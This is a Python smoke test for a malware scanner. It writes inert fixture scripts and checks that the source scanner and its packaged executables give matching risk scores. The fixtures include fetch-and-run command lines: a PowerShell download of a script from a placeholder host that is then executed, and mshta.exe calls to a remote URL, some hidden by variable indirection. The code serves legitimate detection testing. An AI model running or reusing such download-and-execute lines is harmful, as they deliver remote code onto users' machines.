"""Compare source and both packaged scanners on inert script fixtures. Never execute them."""
from __future__ import annotations

import io
import json
import os
from pathlib import Path
import subprocess
import sys
import zipfile

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
from ironshield.scanner import MalwareRiskScanner, ScannerConfig


def main():
    work = ROOT / "build/script-analysis/smoke"
    work.mkdir(parents=True, exist_ok=True)
    os.environ["IRONSHIELD_HOME"] = str(work / "source-home")
    download = "Invoke-WebRequest https://example.invalid/inert.ps1 -OutFile inert.ps1\n"
    fixtures = {
        "two-step.ps1": (download + "& ./inert.ps1").encode(),
        "indirect.cmd": b'set "helper=mshta.exe"\n%helper% https://example.invalid/inert',
        "training.txt": b'Training example only: "mshta.exe https://example.invalid/lesson". Do not run this.',
        "download-only.ps1": download.encode(),
        "unrelated.ps1": (download + "& ./different.ps1").encode(),
        "reassigned.cmd": b'set "helper=mshta.exe"\nset "helper=echo"\n%helper% https://example.invalid/inert',
        "literal.ps1": b'$text = @\'\nmshta.exe https://example.invalid/inert\n\'@',
        "over-budget.ps1": b"Write-Host " + b"a" * 9000,
        "undecodable.ps1": b"\xffnot UTF-8",
    }
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("two-step.ps1", fixtures["two-step.ps1"])
        archive.writestr("undecodable.ps1", fixtures["undecodable.ps1"])
    fixtures["nested.zip"] = stream.getvalue()
    scanner = MalwareRiskScanner(ScannerConfig(cache_enabled=False))
    source = {}
    for name, data in fixtures.items():
        path = work / name
        path.write_bytes(data)
        source[name] = scanner.scan_file(path, use_cache=False).to_dict()

    def comparable(item):
        return {key: item[key] for key in ("sha256", "risk_score", "inspection_status", "verdict", "reasons", "inspection_limits", "signature_status")}

    results = {"source": {name: comparable(item) for name, item in source.items()}}
    assert source["two-step.ps1"]["risk_score"] >= 25
    assert source["indirect.cmd"]["risk_score"] >= 25
    assert source["training.txt"]["risk_score"] == 0
    for name in ("download-only.ps1", "unrelated.ps1", "reassigned.cmd", "literal.ps1"):
        assert source[name]["risk_score"] < 25, source[name]
    for name in ("over-budget.ps1", "undecodable.ps1", "nested.zip"):
        assert source[name]["inspection_status"] == "partial", source[name]
    for executable in ("IronShieldCLI.exe", "IronShield.exe"):
        output = work / (executable + ".json")
        run = subprocess.run([
            str(ROOT / "dist/scanner-accuracy/IronShield" / executable), "scan",
            *(str(work / name) for name in fixtures), "--no-recursive", "--output", str(output),
        ], env=dict(os.environ, IRONSHIELD_HOME=str(work / (executable + "-home"))),
            capture_output=True, text=True, timeout=60, creationflags=subprocess.CREATE_NO_WINDOW)
        if run.returncode:
            raise RuntimeError(run.stderr or run.stdout)
        summary = json.loads(output.read_text(encoding="utf-8"))["summary"]
        assert not summary["cancelled"]
        findings = {Path(item["path"]).name: item for item in summary["findings"]}
        assert findings.keys() == source.keys()
        for name, finding in findings.items():
            assert not finding["error"], finding
            assert comparable(finding) == comparable(source[name]), (executable, name, finding)
            assert [comparable(child) for child in finding["children"]] == [comparable(child) for child in source[name]["children"]]
        results[executable] = {name: comparable(item) for name, item in findings.items()}
    destination = ROOT / "validation/script-analysis/package-smoke.json"
    destination.write_text(json.dumps(results, indent=2), encoding="utf-8")
    print(f"Source and both packaged entry points agree on {len(fixtures)} fixtures, including archive children and inspection limits.")


if __name__ == "__main__":
    main()
